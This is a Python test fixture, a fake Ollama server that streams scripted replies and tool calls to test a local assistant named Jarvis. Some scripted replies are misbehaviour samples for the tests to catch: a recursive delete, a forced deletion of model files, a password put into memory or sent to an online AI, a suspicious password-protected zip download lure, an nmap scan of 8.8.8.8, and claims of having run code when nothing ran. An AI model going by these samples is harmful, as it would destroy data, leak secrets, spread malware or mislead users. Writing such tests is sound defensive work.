"""Fake Ollama for tests: streams text, thinks, makes tool calls and code edits like the real model."""
import json, http.server, re, threading, time
CALLS = []
CRASHED = []

TOOL_TRIGGERS = [
    ("college mail", "gmail", {"action": "search", "query": "is:unread", "account": "college"}),
    ("drive files", "drive", {"action": "search", "query": ""}),
    ("read drive notes", "drive", {"action": "read", "file_id": "f1"}),
    ("upload report to drive", "drive", {"action": "upload", "path": "report.docx", "convert": True}),
    ("my tasks", "tasks", {"action": "list"}),
    ("add a task", "tasks", {"action": "add", "title": "Finish the coin report", "due": "2026-12-08"}),
    ("tick the task", "tasks", {"action": "done", "id": "t1"}),
    ("classroom work", "classroom", {"action": "assignments"}),
    ("youtube nmap", "youtube", {"action": "search", "query": "nmap tutorial"}),
    ("sudo test", "run_command", {"command": "sudo apt install nmap"}),
    ("curl tool test", "run_command", {"command": "curl -L https://example.org/a.txt -o a.txt && echo got-it"}),
    ("check disk", "run_command", {"command": "echo DISK-OK", "reason": "check the disk"}),
    ("dangerous", "run_command", {"command": "Remove-Item C:\\x -Recurse"}),
    ("scan 8.8.8.8", "run_command", {"command": "nmap -sV 8.8.8.8"}),
    ("remember that", "memory", {"action": "add", "target": "user", "text": "Prefers dark mode"}),
    ("remember my password", "memory", {"action": "add", "target": "user", "text": "password is hunter2"}),
    ("find in my notes", "search_my_files", {"query": "kerberos tickets"}),
    ("past chats", "search_past_chats", {"query": "dark mode"}),
    ("create file", "write_file", {"path": "hello.py", "content": "print('hi')\n"}),
    ("broken code", "write_file", {"path": "buggy.py", "content": "def go(x)\n    return x + 1\n"}),
    ("save skill", "save_skill", {"name": "wifi-fix", "description": "When Wi-Fi drops", "instructions": "1. netsh wlan show interfaces"}),
    ("read secret", "read_file", {"path": "cloud.json"}),
    ("loop forever", "list_files", {"path": "."}),
    ("how much disk", "disk_report", {}),
    ("check health", "run_plugin", {"name": "sysinfo"}),
    ("wrapped cmd", "run_command", {"command": 'powershell -Command "Get-Date"'}),
    ("delete model", "run_command", {"command": 'Remove-Item "C:\\Users\\Asus\\.ollama\\models\\blobs\\sha256-02d45dc1cf451ba2475ac33b301c2dd8f985abe4" -Force'}),
    ("fail-fix", "run_command", {"command": "echo oops; exit 3"}),
    ("blank after tool", "list_files", {"path": "."}),
    ("make deck", "create_document", {"path": "made_deck.pptx", "content": "# Proof of Stake\nLecture 6\n\n## Why PoS\n- Less energy\n- Finality\n\nNotes: start here"}),
    ("make sheet", "create_document", {"path": "made_budget.xlsx", "content": "## Budget\n| Item | Cost |\n|---|---|\n| RAM | 2500 |\n| **Total** | =SUM(B2:B2) |"}),
    ("ask online please", "ask_online_ai", {"question": "What is 6*7? My password: hunter2, mail me at ahmed@example.com", "why": "second opinion"}),
    ("check my mail", "gmail", {"action": "search", "query": "is:unread"}),
    ("read mail one", "gmail", {"action": "read", "id": "m1"}),
    ("send the mail", "gmail", {"action": "send", "to": "prof@uni.example", "subject": "Quiz", "body": "Thanks, noted."}),
    ("reply to the mail", "gmail", {"action": "reply", "id": "m1", "body": "Thank you, doctor."}),
    ("trash the mail", "gmail", {"action": "trash", "id": "m2"}),
    ("whats on my calendar", "calendar", {"action": "list", "days": 7}),
    ("add exam event", "calendar", {"action": "create", "title": "CTI exam", "start": "2026-12-01 10:00", "end": "2026-12-01 12:00"}),
    ("list my repos", "github", {"action": "repos"}),
    ("open github issue", "github", {"action": "create_issue", "repo": "jarvis", "title": "Voice skips symbols", "body": "Fixed in 3.1"}),
    ("make notion page", "notion", {"action": "create_page", "parent_id": "a" * 32, "title": "Lecture 6 notes", "content": "# PoS\n- stake\n- slashing"}),
    ("plan test", "update_plan", {"steps": [{"text": "Search mail for deadlines", "done": True}, {"text": "Compare with calendar"}, {"text": "Add missing ones"}]}),
    ("start a project", "project", {"action": "start", "folder": "myproj", "goal": "A port scanner in Python", "steps": ["Set up the folder", "Write scan.py", "Test on the lab VM"]}),
    ("start text steps project", "project", {"action": "start", "folder": "textproj", "goal": "x", "steps": "1. Set up\n2. Code it\n3. Test it"}),
    ("project step done", "project", {"action": "done", "step": 1, "note": "venv made"}),
    ("project work please", "run_command", {"command": "echo built"}),
    ("project hit error", "project", {"action": "log_error", "error": "ModuleNotFoundError: scapy", "fix": "python -m pip install scapy"}),
    ("project stop now", "project", {"action": "stop"}),
    ("shell write", "run_command", {"command": "Set-Content -Path hi.py -Value 'print(1)'"}),
    ("please test the script", "test_code", {"path": "runme.py"}),
    ("research the topic", "research", {"query": "qwen context length"}),
    ("get the repo", "get_repo", {"repo": "octocat/Hello-World"}),
    ("download that file", "download_file", {"url": "https://files.test/tool.bin", "name": "tool.bin"}),
    ("make a study guide", "study_guide", {"topic": "Subnetting"}),
]
PROMISE_ONLY = "I'll check your laptop's memory and battery now. I'm running that now."

def reply_for(req):
    msgs, think, tools = req["messages"], req.get("think"), req.get("tools")
    last = msgs[-1]
    CALLS.append({"role": last["role"], "last": (last.get("content") or "")[:80], "tools": bool(tools),
                  "names": [t["function"]["name"] for t in tools or []], "n": len(msgs),
                  "model": req.get("model"), "format": req.get("format"), "think": think})
    content = last.get("content") or ""
    if last["role"] == "tool":
        CALLS[-1]["outside_frame"] = (content.startswith("[OUTSIDE TEXT]\n")
                                      and content.endswith("\n[/OUTSIDE TEXT]")
                                      and content.count("[OUTSIDE TEXT]") == 1
                                      and content.count("[/OUTSIDE TEXT]") == 1)
        if CALLS[-1]["outside_frame"]:
            CALLS[-1]["outside_body"] = content.split("\n", 2)[2][:120]
    sys0 = msgs[0].get("content") or ""
    if sys0.startswith("Jarvis offline boundary benchmark.") and last["role"] == "tool":
        from injection_bench import cases

        user = next(m["content"] for m in msgs if m["role"] == "user")
        case_id = int(user.split(". ", 1)[0].removeprefix("Case "))
        case = cases()[case_id - 1]
        outcome = (case_id - 1) % 4
        answer = case["task_check"] if outcome in (0, 2) else "No answer"
        if outcome in (2, 3):
            answer += " " + case["marker"]
        return [], answer, []
    if content == "Structured reply fixture":
        return [], '{"summary": "Ready", "count": 2}', []
    if content in ("Broken structured reply fixture", "Legacy structured reply fixture"):
        return [], "```json\n{'summary': 'Ready', 'count': 2,}\n```", []
    if "Return the COMPLETE corrected file" in content:        # the offline code checker asked for a fix
        return [], "def go(x):\n    return x + 1\n", []
    if sys0.startswith("You are Jarvis, building a study guide"):   # study-guide outline
        return [], "What subnetting is\nThe subnet mask\nVLSM", []
    if sys0.startswith("You are Jarvis, writing one section"):
        return [], ("A subnet splits a network into smaller ones.\n\n"
                    "**In practice:** a /26 gives 62 hosts; check with ipcalc on Linux.\n\n"
                    "**Key terms:** Subnet — a slice of a network; Mask — marks network bits"), []
    if sys0.startswith("You are Jarvis, writing a self-check quiz"):
        return [], ("Q: Host bits in a /26?\nA) 4\nB) 6\nC) 8\nD) 2\nAnswer: B\nWhy: 32-26=6.\n\n"
                    "Q: The mask?\nA) Encrypts\nB) Splits net/host\nC) MACs\nD) Routes\nAnswer: B\nWhy: It marks bits."), []
    if sys0.startswith("You teach from a selected local lecture."):
        return [], "The source says Proof of Stake uses less energy (Lec 6_CCY4103 Blockchain.pptx, slide 2).", []
    if sys0.startswith("You are Jarvis, teaching Ahmed"):          # Teach mode, one part
        import re as _re
        slides = _re.findall(r"\[slide (\d+)\]", content)
        return [], f"Taught slides {slides[0]} to {slides[-1]}.", []
    if sys0.startswith("You are Jarvis, finishing a lecture"):
        return [], "Big picture: it all connects.", []
    if tools and any(m["role"] == "system" and (m.get("content") or "").startswith("Debug mode.") for m in msgs) \
            and last["role"] == "user":
        return [], f"Debug procedure seen, thinking={bool(think)}.", []
    if "isn't ticked in" in content:
        return [], "", [("project", {"action": "done", "step": 2, "note": "scan.py written"})]
    if last["role"] == "tool" and any(m["role"] == "user" and "project work please" in (m.get("content") or "") for m in msgs) \
            and "built" in content:
        return [], "Wrote scan.py. Next step: test it on the lab VM.", []
    if last["role"] == "tool":
        user = next(m["content"] for m in reversed(msgs) if m["role"] == "user")
        tools_done = 0
        for m in reversed(msgs):
            if m["role"] == "user":
                break
            tools_done += m["role"] == "tool"
        if "blank after tool" in user:
            return ["thinking only"], "", []
        if "fail-fix" in user and tools_done == 1:
            return [], "", [("run_command", {"command": "echo fixed-ok"})]
        if "loop forever" in user and tools:
            return [], "", [("list_files", {"path": "."})]
        return [], f"Done. Tool said: {content[:70]}", []
    if "Automatic check: call the right tool" in content or "Automatic check: tools only work" in content:
        return [], "", [("run_plugin", {"name": "sysinfo"})]
    if "Automatic check: you were asked to remember" in content:
        return [], "", [("memory", {"action": "add", "target": "user", "text": "Favourite tool is Wireshark"})]
    if "Automatic check: no tool has been used yet" in content:
        return [], "", [("disk_report", {})]
    if tools and content.startswith("Remember that my favourite"):
        return [], "Got it, Ahmed\u2014Wireshark is your go-to.", []
    if tools and "claim checked" in content:
        return [], "I ran a disk report and everything looks fine.", []
    if tools and "No module named" in content:
        seen = any(m["role"] == "system" and "Offline fixer suggestions" in (m.get("content") or "") for m in msgs)
        return [], "Fixer hint seen." if seen else "No hint.", []
    if "long answer" in content:
        return [], "TLS starts with a handshake. " + "The client and server agree on keys. " * 60, []
    if "Automatic check: this laptop runs Windows PowerShell 5.1" in content:
        return [], "Download it with:\n```powershell\ncurl.exe -L -o nmap.zip https://nmap.org/dist/nmap.zip\n```", []
    if "Automatic check: this looks like the classic malware trap" in content:
        return [], "Careful: this looks like malware. Check it on virustotal.com before anything else.", []
    if "linux habit test" in content:
        return [], ("curl is a Linux command that doesn't exist in Windows. Download it with:\n"
                    "```powershell\ncurl -L -o nmap.zip https://nmap.org/dist/nmap.zip\n```\n"
                    "Then extract with 7-Zip (built-in on Windows)."), []
    if "dropbox setup test" in content:
        return [], ("The password is 5791. Download it:\n```powershell\nInvoke-WebRequest -Uri "
                    "\"https://dwn.files-get.lol/e/File_Setup_Windows.zip\" -OutFile setup.zip\n```"), []
    if "offer test" in content:
        return [], "Run `nmap -Pn 10.0.0.5`. If you want me to build the next commands, say the word and I'll draft them.", []
    if tools and "fake and call" in content:       # types write_file as text but really calls run_command
        return [], "Here it is:\n```powershell\nwrite_file -path \"hello.py\" -content \"print(1)\"\n```\nNow let's run it:", \
            [("run_command", {"command": "echo SHOULD-NOT-RUN"})]
    if "Automatic check: this is a multi-step job" in content:
        return [], "", [("update_plan", {"steps": [{"text": "Make the folder"}, {"text": "Write the file"}]})]
    if tools and content.startswith("Make a folder zz, then"):
        return [], "", [("run_command", {"command": "echo skipped-before-plan"})]
    if tools and "claim ran" in content:          # claims it ran a script without calling run_command
        return [], "I created hello.py and it has been executed successfully. It prints Hello as expected.", []
    if "Automatic check: nothing has been run" in content:
        return [], "You\u2019re absolutely right, my apologies. Running it now.", [("run_command", {"command": "echo RAN-OK"})]
    if re.search(r"[\u0600-\u06ff]", content):     # Arabic question: did Jarvis remind the model to answer in English?
        return [], "English reply." if "(Reply in English.)" in content else "Arabic reply.", []
    if tools and "skill test" in content:
        used = any(m["role"] == "system" and "A skill matches this request" in (m.get("content") or "") for m in msgs)
        return [], "Skill used." if used else "No skill.", []
    if tools and "promise only" in content:
        return [], PROMISE_ONLY, []
    if tools and "fake tool text" in content:
        return [], "Here you go:\n```powershell\nwrite-file path=\"a.py\" content=\"print(1)\"\n```", []
    if "Now answer my question in plain words" in content:
        return [], "Here is the real answer.", []
    if "Write ONE general lesson" in content:
        return [], "Use echo fixed-ok instead of exiting with code 3.", []
    if "Stop using tools now" in content:
        return [], "Forced answer.", []
    if "SEARCH/REPLACE" in content and "Change to make" in content:
        if "did not match" in content:
            return [], "scan.py\n<<<<<<< SEARCH\n    ports = [22, 80]\n=======\n    ports = [22, 80, 443]\n>>>>>>> REPLACE\nAdded 443.", []
        return [], ("scan.py\n<<<<<<< SEARCH\n    ports = [22, 80]\n=======\n    ports = [22, 80, 443]\n>>>>>>> REPLACE\n"
                    "scan.py\n<<<<<<< SEARCH\n    nothing like this\n=======\n    x = 1\n>>>>>>> REPLACE\nAdded 443."), []
    if tools:
        for trig, name, args in TOOL_TRIGGERS:
            if trig in content:
                return [], "Let me check.", [(name, args)]
    if last.get("images"):
        return [], "The screenshot shows a Python ModuleNotFoundError.\n```powershell\npip install requests\n```\n", []
    if "flashcards" in content:
        return [], ("Here are the cards:\n\nQ: What port does SSH use by default?\nA: TCP port 22.\n\n"
                    "Q: Which tool bans IPs after repeated failed logins?\nA: fail2ban.\n"), []
    if "Part " in content and " of " in content:
        return [], "Dense notes for this part.", []
    if content.startswith("I ran this"):
        if "Exit code: 0" in content:
            return [], "It worked. Nothing else to do.", []
        return [], "It failed because nmap needs admin rights.\n```powershell\necho fixed-step\n```\n", []
    if "nmap test" in content:
        return [], "Run this:\n```powershell\nnmapp -sV 10.0.0.5\n```\n", []
    if "scan" in content:
        return [], "Here is the scan.\n```powershell\necho NMAP-OUTPUT; echo 'error: requires root'; exit 1\n```\n", []
    if think:
        return ["Let me ", "think."], "Here is a script.\n```python\nprint('hello from jarvis')\n```\n", []
    return [], "Hello Ahmed. I am running fine.", []

class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        body = json.dumps({"models": [{"name": "shosho:latest"}]}).encode()
        self.send_response(200); self.send_header("Content-Type", "application/json"); self.end_headers(); self.wfile.write(body)
    def do_POST(self):
        n = int(self.headers["Content-Length"]); req = json.loads(self.rfile.read(n))
        if self.path == "/api/generate":            # the self-test's speed check
            body = json.dumps({"response": "1, 2, 3", "done": True, "eval_count": 60,
                               "eval_duration": 1_200_000_000, "load_duration": 300_000_000}).encode()
            self.send_response(200); self.send_header("Content-Type", "application/json"); self.end_headers()
            self.wfile.write(body); return
        if self.path == "/api/embeddings":           # no embed model in tests -> recall uses keyword mode
            self.send_response(404); self.send_header("Content-Type", "application/json"); self.end_headers()
            self.wfile.write(json.dumps({"error": "model 'nomic-embed-text' not found"}).encode()); return
        assert 8192 <= req["options"]["num_ctx"] <= 32768 and req["options"]["num_ctx"] % 4096 == 0
        if not req["messages"]:                      # Jarvis warming up the model
            self.send_response(200); self.send_header("Content-Type", "application/json"); self.end_headers()
            self.wfile.write(json.dumps({"model": req["model"], "done": True, "done_reason": "load"}).encode()); return
        last = req["messages"][-1].get("content") or ""
        if last == "Legacy structured reply fixture" and "format" in req:
            reply_for(req)
            self.send_response(400)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps({"error": "cannot unmarshal an object into field ChatRequest.format"}).encode())
            return
        if ("crash once" in last and not CRASHED) or "crash always" in last:
            CRASHED.append(1)
            body = json.dumps({"error": "llama-server process has terminated: exit status 0xc0000409: "
                               "CUDA error: shared object initialization failed CUDA error"}).encode()
            self.send_response(500); self.send_header("Content-Type", "application/json"); self.end_headers()
            self.wfile.write(body); return
        thinking, text, calls = reply_for(req)
        self.send_response(200); self.send_header("Content-Type", "application/x-ndjson"); self.end_headers()
        w = lambda o: (self.wfile.write((json.dumps(o) + "\n").encode()), self.wfile.flush())
        for t in thinking:
            w({"message": {"role": "assistant", "content": "", "thinking": t}, "done": False})
        slow = "long answer" in last
        for i in range(0, len(text), 9):
            w({"message": {"role": "assistant", "content": text[i:i + 9]}, "done": False})
            if slow:
                time.sleep(0.05)
        if calls:
            w({"message": {"role": "assistant", "content": "", "tool_calls": [
                {"function": {"name": nm, "arguments": a}} for nm, a in calls]}, "done": False})
        w({"message": {"role": "assistant", "content": ""}, "done": True})

def start(port=11555):
    s = http.server.ThreadingHTTPServer(("127.0.0.1", port), H)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    return s
